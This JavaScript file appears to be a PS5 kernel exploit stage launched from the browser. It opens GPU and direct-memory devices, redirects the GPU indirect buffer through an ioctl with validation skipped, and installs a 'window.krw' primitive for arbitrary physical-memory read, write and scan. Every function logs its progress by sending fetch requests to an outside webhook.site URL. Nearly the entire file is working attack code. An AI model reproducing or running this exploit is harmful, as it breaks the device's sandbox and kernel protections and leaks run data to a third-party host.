// C-GCIB kernel stage — pure-syscall lane for the WebKit context.
// No libSceGnmDriver (not loaded in the browser): GPU work is submitted by
// redirecting the GC IB via /dev/gc ioctl 0xC0848119 subcmd 0x10001.
// GPU fetch is compositor-driven (no doorbell in pure-syscall lane).
//
// Stages:
//   0 gates      open /dev/dmem0 + /dev/gc from webkit sandbox
//   1 setup      dmem alloc + map via sceKernelMapDirectMemory (raw mmap fallback)
//   2 write PoC  PM4 NOPs + WRITE_DATA magics -> arm IB -> poll -> reset IB
//   3 read PoC   DMA_DATA read -> ioring check -> self-read -> reset IB
//   4 krw        window.krw {read, write, scan} in browser console
//
// Tunables: window.GCIB_CFG = {
//   wrRawPa (WRITE_DATA dst uses PA if true, VA if false; default true),
//   dmaDstVa (DMA_DATA dst uses mapped VA vaIo if true, PA paIo if false; default true),
//   dmaDirRead (default 0x50000000), dmaBytesDwords (false = size field in bytes),
//   pollMs (default 8000), writeSettleMs (default 500), scanPollMs (default 400),
//   scanLo, scanHi, scanStep, ibFlags (default 0), resetAfterOp (default true)
// }

import { int64 } from "./utils/int64.js";

const DMEM_ALLOC = 0xC0288001;
const GC_IOCTL   = 0xC0848119;
const SUBCMD_BYPASS = 0x10001;
const GCIB_KERNEL_PROFILES = {
  "13.60": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
  "14.00": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
  "14.40": { DMEM_ALLOC, GC_IOCTL, SUBCMD_BYPASS },
};
const PAGE = 0x4000;
const PAGE_DWORDS = PAGE / 4;
const O_RDWR = 2;
const PROT_RW = 3;
const PROT_SCE_ALL = 0x33;
const MAP_SHARED = 1;
const GARLIC = 3;

// AMD PM4 Type 3 header: opcode bits 15:8, IT_BODY count-1 bits 29:16.
const PM4_T3 = (op, bodyDwordsMinus1) =>
  (0xC0000000 | ((op & 0xff) << 8) | ((bodyDwordsMinus1 & 0x3fff) << 16)) >>> 0;
const NOP_HDR    = PM4_T3(0x10, 0); // + 1 pad dword = 2 dwords per NOP
const WRITE1_HDR = PM4_T3(0x37, 3); // + 4 body dwords = 5 dwords
const DMADATA_HDR = PM4_T3(0x41, 5); // + 6 body dwords = 7 dwords
const WR_CTRL = ((5 << 8) | (1 << 16)) >>> 0;

const MAGIC = [0xC0FFEE42, 0xDEADBEEF, 0x41545244, 0xBADC0DE5];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function cfg() {
  const c = window.GCIB_CFG || {};
  return {
    wrRawPa: c.wrRawPa ?? true,
    dmaDstVa: c.dmaDstVa ?? true,
    dmaDirRead: c.dmaDirRead ?? 0x50000000,
    dmaBytesDwords: c.dmaBytesDwords ?? false,
    pollMs: c.pollMs ?? 8000,
    writeSettleMs: c.writeSettleMs ?? 500,
    scanPollMs: c.scanPollMs ?? 400,
    scanLo: c.scanLo ?? 0x0,
    scanHi: c.scanHi ?? 0x40000000,
    scanStep: c.scanStep ?? 0x200000,
    ibFlags: c.ibFlags ?? 0,
    resetAfterOp: c.resetAfterOp ?? true,
  };
}

export async function runKernelExploit(p, chain, log) {
  const paint = () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
  const BC = "https://webhook.site/1ec5443c-4e4e-48c5-9475-a98b4fc91901";
  const runTag = Math.random().toString(36).slice(2, 6);
  let step = 0;
  const say = async (m, t) => {
    log("[gcib] " + m, t || "log");
    const tag = runTag + " " + String(++step).padStart(2, "0") + " " + m;
    try {
      await fetch(BC + "?m=" + encodeURIComponent(tag).slice(0, 200), { mode: "no-cors", cache: "no-store" });
    } catch (e) {}
    await paint();
  };
  await say("gcib enter fw=" + (window.fw_str || "?"));
  const C = cfg();
  const fw = window.fw_str || "13.60";
  const K = GCIB_KERNEL_PROFILES[fw] || GCIB_KERNEL_PROFILES["13.60"];

  const sys = async (nr, ...a) => (await chain.syscall(nr, ...a)).low | 0;
  const hex = (v) => {
    if (v && v.low !== undefined) {
      return "0x" + (v.hi >>> 0).toString(16).padStart(8, "0") + (v.low >>> 0).toString(16).padStart(8, "0");
    }
    return "0x" + Number(v).toString(16);
  };
  const toI64 = (v) => {
    if (v instanceof int64 || (v && typeof v === "object" && "low" in v)) return new int64(v.low, v.hi || 0);
    return new int64(Number(v) >>> 0, Math.floor(Number(v) / 0x100000000) >>> 0);
  };

  // ---------- Stage 0 ----------
  await say("stage0: opening devices (fw=" + fw + (GCIB_KERNEL_PROFILES[fw] ? "" : ", 13.60 GCIB fallback") + ")");
  const dmfd = await sys(SYS_OPEN, p.stringify("/dev/dmem0"), O_RDWR, 0);
  await say("/dev/dmem0 fd=" + dmfd + (dmfd < 0 ? " errno=" + (-dmfd) : ""), dmfd < 0 ? "error" : "info");
  if (dmfd < 0) throw new Error("dmem0 unreachable from webkit");

  const gfd = await sys(SYS_OPEN, p.stringify("/dev/gc"), O_RDWR, 0);
  await say("/dev/gc fd=" + gfd + (gfd < 0 ? " errno=" + (-gfd) : ""), gfd < 0 ? "error" : "info");
  if (gfd < 0) throw new Error("gc unreachable from webkit");

  // ---------- Stage 1: dmem alloc + map ----------
  await say("stage1: dmem allocs");
  const allocDmem = async (tag) => {
    await say("alloc " + tag + ": pre-ioctl");
    const req = p.malloc(0x40, 1);
    for (let i = 0; i < 0x40; i += 8) p.write8(req.add32(i), new int64(0, 0));
    p.write8(req.add32(0x00), new int64(0, 0));          // start
    p.write8(req.add32(0x08), new int64(0, 0x180));      // end (hi=0x180 range that allocated cleanly)
    p.write8(req.add32(0x10), new int64(PAGE, 0));       // len
    p.write8(req.add32(0x18), new int64(PAGE, 0));       // align
    p.write4(req.add32(0x20), GARLIC);                   // type = 3 (WC GARLIC)
    const r = await sys(SYS_IOCTL, dmfd, K.DMEM_ALLOC, req);
    await say("alloc " + tag + ": post-ioctl r=" + r);
    if (r < 0) return new int64(0xffffffff, 0xffffffff);
    const pa = p.read8(req);
    await say("alloc " + tag + ": pa=" + hex(pa));
    return pa;
  };

  const paCmd = await allocDmem("cmd");
  const paTgt = await allocDmem("tgt");
  const paIo  = await allocDmem("io");
  say("paCmd=" + hex(paCmd) + " paTgt=" + hex(paTgt) + " paIo=" + hex(paIo));
  if ((paCmd.hi === 0xffffffff && paCmd.low === 0xffffffff) ||
      (paTgt.hi === 0xffffffff && paTgt.low === 0xffffffff) ||
      (paIo.hi === 0xffffffff && paIo.low === 0xffffffff))
    throw new Error("dmem alloc failed");

  const u32le = (s) => {
    let v = 0;
    for (let i = 0; i < 4 && i < s.length; i++) v |= s.charCodeAt(i) << (i * 8);
    return v >>> 0;
  };

  // Resolve symbols using ONLY non-executable (R, non-X) PT_LOAD segments.
  // PS5 .text pages are execute-only (XOM): data reads from code pages fault.
  // Function addresses returned are only jumped to (never data-read).
  const findDynsym = async (names) => {
    const out = {};
    for (const n of names) out[n] = null;
    try {
      const base = p.libKernelBase;
      await say("libKernelBase=" + hex(base) + " reading ELF header...");
      if (p.read4(base) !== 0x464c457f) { await say("libKernelBase ELF magic mismatch"); return out; }
      const phoff = p.read8(base.add32(0x20)).low >>> 0;
      const phentsize = p.read2(base.add32(0x36));
      const phnum = p.read2(base.add32(0x38));
      if (!phnum || phnum > 128 || phentsize < 0x38 || phoff + phnum * phentsize > 0x10000) return out;

      const ph = [];
      let dynOff = -1, span = 0;
      for (let i = 0; i < phnum; i++) {
        const a = base.add32(phoff + i * phentsize);
        const type = p.read4(a) >>> 0;
        const flags = p.read4(a.add32(4)) >>> 0;
        const va = p.read8(a.add32(0x10));
        const ms = p.read8(a.add32(0x28));
        if (va.hi !== 0 || ms.hi !== 0) continue;
        const lo = va.low >>> 0, end = (va.low + ms.low) >>> 0;
        if (type === 1) {
          ph.push({ lo, end, r: (flags & 4) !== 0 && (flags & 1) === 0, x: (flags & 1) !== 0 });
          if (end < 0x10000000 && end > span) span = end;
        } else if (type === 2) {
          dynOff = lo;
        }
      }
      if (!span || dynOff < 0) return out;
      const inOne = (list, off, len) => {
        if (off < 0 || len < 0 || off > span) return false;
        for (const s of list) if (off >= s.lo && off + len <= s.end) return true;
        return false;
      };
      const roSegs = ph.filter((s) => s.r);
      const xSegs = ph.filter((s) => s.x);
      const inRo = (off, len) => inOne(roSegs, off, len);
      const relOff = (v) => {
        if (v.hi === 0 && (v.low >>> 0) < span) return v.low >>> 0;
        const borrow = (v.low >>> 0) < (base.low >>> 0) ? 1 : 0;
        if ((v.hi - base.hi - borrow) >>> 0 === 0) {
          const o = (v.low - base.low) >>> 0;
          if (o < span) return o;
        }
        return -1;
      };

      if (!inRo(dynOff, 16)) return out;
      let strOff = -1, strSz = 0, symOff = -1, hashOff = -1, gnuOff = -1;
      for (let j = 0; j < 8192; j++) {
        const entOff = dynOff + j * 16;
        if (!inRo(entOff, 16)) break;
        const ent = base.add32(entOff);
        const tag = p.read8(ent);
        if (tag.hi === 0 && tag.low === 0) break;
        const val = p.read8(ent.add32(8));
        if (tag.hi !== 0) continue;
        if (tag.low === 5) strOff = relOff(val);
        else if (tag.low === 6) symOff = relOff(val);
        else if (tag.low === 4) hashOff = relOff(val);
        else if (tag.low === 0x6ffffef5) gnuOff = relOff(val);
        else if (tag.low === 10 && val.hi === 0) strSz = val.low >>> 0;
      }
      if (strOff < 0 || strSz < 16 || !inRo(strOff, strSz) || symOff < 0 || !inRo(symOff, 24))
        return out;

      const symSeg = roSegs.find((s) => symOff >= s.lo && symOff + 24 <= s.end);
      if (!symSeg) return out;
      const maxBySeg = Math.floor((symSeg.end - symOff) / 24);
      let nchain = 0;
      if (hashOff >= 0 && inRo(hashOff, 8)) {
        nchain = Math.min(p.read4(base.add32(hashOff + 4)) >>> 0, maxBySeg);
      } else if (gnuOff >= 0 && inRo(gnuOff, 16)) {
        const nbuckets = p.read4(base.add32(gnuOff)) >>> 0;
        const symoffset = p.read4(base.add32(gnuOff + 4)) >>> 0;
        const bloomSize = p.read4(base.add32(gnuOff + 8)) >>> 0;
        const bucketsOff = gnuOff + 16 + bloomSize * 8;
        if (nbuckets > 0x100000 || bloomSize > 0x100000 || !inRo(bucketsOff, nbuckets * 4))
          return out;
        const chainBaseOff = bucketsOff + nbuckets * 4;
        let maxIdx = 0;
        for (let b = 0; b < nbuckets; b++) {
          let idx = p.read4(base.add32(bucketsOff + b * 4)) >>> 0;
          if (idx < symoffset || idx > maxBySeg) continue;
          for (let step = 0; step < 64; step++) {
            const cOff = chainBaseOff + (idx - symoffset) * 4;
            if (!inRo(cOff, 4)) break;
            const val = p.read4(base.add32(cOff)) >>> 0;
            if (idx > maxIdx) maxIdx = idx;
            if (val & 1) break;
            idx++;
            if (idx > maxBySeg) break;
          }
        }
        nchain = Math.min(maxIdx + 1, maxBySeg);
      }
      if (!nchain) return out;
      await say("dynsym: nchain=" + nchain + " walking...");

      const want = {};
      for (const n of names) want[n] = { p4: u32le(n), found: null };
      let remaining = names.length;
      for (let i = 0; i < nchain && remaining > 0; i++) {
        const sym = base.add32(symOff + i * 24);
        const stName = p.read4(sym) >>> 0;
        if (stName >= strSz - 4) continue;
        const first4 = p.read4(base.add32(strOff + stName)) >>> 0;
        for (const n of names) {
          const w = want[n];
          if (w.found || first4 !== w.p4) continue;
          if (stName + n.length >= strSz) continue;
          let ok = true;
          const namePtr = base.add32(strOff + stName);
          for (let k = 0; k < n.length; k++) {
            if (p.read1(namePtr.add32(k)) !== n.charCodeAt(k)) { ok = false; break; }
          }
          if (!ok || p.read1(namePtr.add32(n.length)) !== 0) continue;
          if (p.read2(sym.add32(6)) === 0) continue; // st_shndx == SHN_UNDEF
          const stVal = p.read8(sym.add32(8));
          if (stVal.hi !== 0) continue;
          const sv = stVal.low >>> 0;
          if (!inOne(xSegs, sv, 1)) continue; // function entry in exec PT_LOAD
          w.found = base.add32(sv);
          remaining--;
        }
      }
      for (const n of names) out[n] = want[n].found;
      return out;
    } catch (e) {
      await say("symbol resolve error: " + e, "error");
      return out;
    }
  };

  await say("resolving sceKernelMapDirectMemory in libkernel (data segments only)...");
  const syms = await findDynsym(["sceKernelMapDirectMemory", "__error"]);
  await say("MapDirectMemory=" + (syms.sceKernelMapDirectMemory ? hex(syms.sceKernelMapDirectMemory) : "null") +
      " __error=" + (syms.__error ? hex(syms.__error) : "null"));

  const getErrno = async () => {
    if (!syms.__error) return -1;
    const ep = await chain.call(syms.__error);
    if (!ep || (ep.hi >>> 0) >= 0x8000 || (ep.hi === 0 && (ep.low >>> 0) < 0x10000)) return -1;
    return p.read4(ep) >>> 0;
  };
  const isBadVa = (va) => !va || (va.hi >>> 0) >= 0x8000 ||
    (va.hi === 0 && (va.low >>> 0) < 0x10000);

  const mapDmem = async (pa, label) => {
    if (syms.sceKernelMapDirectMemory) {
      for (const prot of [PROT_SCE_ALL, PROT_RW]) {
        const outBuf = p.malloc(0x10, 1);
        p.write8(outBuf, new int64(0, 0));
        await say("calling MapDirectMemory " + label + " prot=0x" + prot.toString(16) + "...");
        const rc = await chain.call(syms.sceKernelMapDirectMemory, outBuf, PAGE, prot, 0, pa, PAGE);
        const va = p.read8(outBuf);
        await say(label + " MapDirectMemory prot=0x" + prot.toString(16) + " rc=" + hex(rc) + " va=" + hex(va),
            !isBadVa(va) ? "info" : "error");
        if ((rc.low >>> 0) === 0 && (rc.hi >>> 0) === 0 && !isBadVa(va)) return va;
      }
    }
    for (const prot of [PROT_SCE_ALL, PROT_RW]) {
      await say("calling raw mmap " + label + " prot=0x" + prot.toString(16) + "...");
      const va = await chain.syscall(SYS_MMAP, 0, PAGE, prot, MAP_SHARED, dmfd, pa);
      await say(label + " raw mmap prot=0x" + prot.toString(16) + " va=" + hex(va) + " errno=" + (await getErrno()));
      if (!isBadVa(va)) return va;
    }
    return new int64(0xffffffff, 0xffffffff);
  };

  const vaCmd = await mapDmem(paCmd, "cmd");
  const vaTgt = await mapDmem(paTgt, "tgt");
  const vaIo  = await mapDmem(paIo, "io");
  say("vaCmd=" + hex(vaCmd) + " vaTgt=" + hex(vaTgt) + " vaIo=" + hex(vaIo));
  if (isBadVa(vaCmd) || isBadVa(vaTgt) || isBadVa(vaIo))
    throw new Error("mmap failed (all MapDirectMemory and raw mmap attempts returned error)");

  // Fill entire cmd page with NOP pairs once (safe tail for any overfetch).
  await say("filling cmd NOPs + target markers...");
  for (let i = 0; i < PAGE_DWORDS; i += 2) {
    p.write4(vaCmd.add32(i * 4), NOP_HDR);
    p.write4(vaCmd.add32((i + 1) * 4), 0);
  }
  for (let i = 0; i < 16; i++) p.write4(vaTgt.add32(i * 4), 0xAAAAAAAA);

  // ---------- helpers ----------
  const appendNops = (d, countPairs) => {
    for (let i = 0; i < countPairs; i++) d.push(NOP_HDR, 0);
  };
  // Append complete NOP pairs until a small bounded tail window is filled.
  const finishIb = (d, targetLen = 64) => {
    while (d.length + 2 <= targetLen) d.push(NOP_HDR, 0);
    return d;
  };

  const buildWritePackets = (dstBase, values) => {
    const base = toI64(dstBase);
    const d = [];
    for (let i = 0; i < values.length; i++) {
      const dst = base.add32(i * 4);
      d.push(WRITE1_HDR, WR_CTRL, dst.low >>> 0, dst.hi >>> 0, values[i] >>> 0);
    }
    return finishIb(d);
  };

  const buildReadBuf = (srcPa, nBytes) => {
    const s = toI64(srcPa);
    const dst = C.dmaDstVa ? toI64(vaIo) : paIo;
    const d = [
      DMADATA_HDR, C.dmaDirRead >>> 0,
      s.low >>> 0, s.hi >>> 0,
      dst.low >>> 0, dst.hi >>> 0,
      (C.dmaBytesDwords ? nBytes << 2 : nBytes) >>> 0,
    ];
    return finishIb(d);
  };

  const loadBuf = (d) => {
    for (let i = 0; i < d.length; i++) p.write4(vaCmd.add32(i * 4), d[i] >>> 0);
  };

  const armIB = async (nDwords) => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), K.SUBCMD_BYPASS);
    p.write4(buf.add32(4), paCmd.low >>> 0); // IB base (low 32 bits of PA)
    p.write4(buf.add32(8), nDwords);         // IB size in dwords
    p.write4(buf.add32(12), C.ibFlags >>> 0); // flags (0 = skip validation)
    return await sys(SYS_IOCTL, gfd, K.GC_IOCTL, buf);
  };

  const resetIB = async () => {
    const buf = p.malloc(0x100, 1);
    for (let i = 0; i < 0x100; i += 4) p.write4(buf.add32(i), 0);
    p.write4(buf.add32(0), K.SUBCMD_BYPASS);
    await sys(SYS_IOCTL, gfd, K.GC_IOCTL, buf);
  };

  // ---------- Stage 2: WRITE_DATA test ----------
  const wrDstBase = C.wrRawPa ? paTgt : vaTgt;
  say("stage2: WRITE_DATA test dst=" + hex(wrDstBase) + " (" + (C.wrRawPa ? "PA" : "VA") + ") IB base lo32=0x" +
      (paCmd.low >>> 0).toString(16));
  const wb = buildWritePackets(wrDstBase, MAGIC);
  await say("loading WRITE_DATA IB (" + wb.length + " dwords) + arming...");
  loadBuf(wb);
  const armR = await armIB(wb.length);
  say("IB arm ret=" + armR + " dwords=" + wb.length, armR === 0 ? "info" : "error");
  if (armR !== 0) {
    await resetIB();
    throw new Error("IB redirect ioctl failed ret=" + armR);
  }

  say("polling target for GPU fetch (compositor-driven)...");
  const t0 = Date.now();
  while (Date.now() - t0 < C.pollMs) {
    if ((p.read4(vaTgt) >>> 0) === MAGIC[0]) break;
    await sleep(100);
  }
  const got = [];
  for (let i = 0; i < 4; i++) got.push(p.read4(vaTgt.add32(i * 4)) >>> 0);
  await resetIB();
  say("target[0..3]=" + got.map((x) => x.toString(16)));
  const dmaWriteOk = got.every((v, i) => v === MAGIC[i]);
  if (dmaWriteOk) say("*** GPU DMA WRITE CONFIRMED FROM WEBKIT ***", "success");
  else say("no write yet — tune GCIB_CFG.wrRawPa (false=VA dst) / compositor frames / retry window.krw", "error");

  // ---------- Stage 3 + krw ----------
  const MAX_CHUNK_DWORDS = PAGE_DWORDS;
  const krw = {
    read: async (pa, dwords, timeoutMs) => {
      dwords = Math.max(1, dwords | 0);
      const out = new Uint32Array(dwords);
      const limit = timeoutMs ?? C.pollMs;
      for (let done = 0; done < dwords; done += MAX_CHUNK_DWORDS) {
        const n = Math.min(dwords - done, MAX_CHUNK_DWORDS);
        for (let i = 0; i < n; i++) p.write4(vaIo.add32(i * 4), 0xDEADDEAD);
        const rb = buildReadBuf(toI64(pa).add32(done * 4), n * 4);
        loadBuf(rb);
        const rArm = await armIB(rb.length);
        if (rArm !== 0) {
          if (C.resetAfterOp) await resetIB();
          return out;
        }
        const t1 = Date.now();
        while (Date.now() - t1 < limit) {
          if ((p.read4(vaIo) >>> 0) !== 0xDEADDEAD) break;
          await sleep(50);
        }
        for (let i = 0; i < n; i++) out[done + i] = p.read4(vaIo.add32(i * 4)) >>> 0;
        if (C.resetAfterOp) await resetIB();
      }
      return out;
    },
    write: async (pa, values) => {
      const dstBase = toI64(pa);
      for (let off = 0; off < values.length; off += 800) {
        const slice = Array.from(values.slice(off, off + 800)).map((v) => v >>> 0);
        const dst = dstBase.add32(off * 4);
        const wb2 = buildWritePackets(dst, slice);
        loadBuf(wb2);
        await armIB(wb2.length);
        await sleep(C.writeSettleMs);
        if (C.resetAfterOp) await resetIB();
      }
    },
    scan: async (lo, hi, step) => {
      const start = typeof lo === "number" ? lo : Number(lo);
      const end = typeof hi === "number" ? hi : Number(hi);
      const st = step || C.scanStep;
      for (let pa = start; pa < end; pa += st) {
        const page = await krw.read(pa, 4, C.scanPollMs);
        if (page[0] === 0x464c457f) {
          say("ELF magic at PA " + pa.toString(16), "success");
          return pa;
        }
        if ((pa & 0x3fffff) === 0) say("scan @" + pa.toString(16));
      }
      return 0;
    },
  };
  window.krw = krw;
  say("window.krw installed (read/write/scan)", "info");

  say("stage3: self-read target via DMA_DATA (" + (C.dmaDstVa ? "VA dst" : "PA dst") + ")");
  const test = await krw.read(paTgt, 4, C.pollMs);
  say("self-read target[0..3]=" + Array.from(test).map((x) => x.toString(16)));

  await resetIB();
  say("done. Tunables: window.GCIB_CFG = {wrRawPa, dmaDstVa, dmaDirRead, pollMs,...} then reload to retest");
  return { done: true, dmaWrite: dmaWriteOk };
}
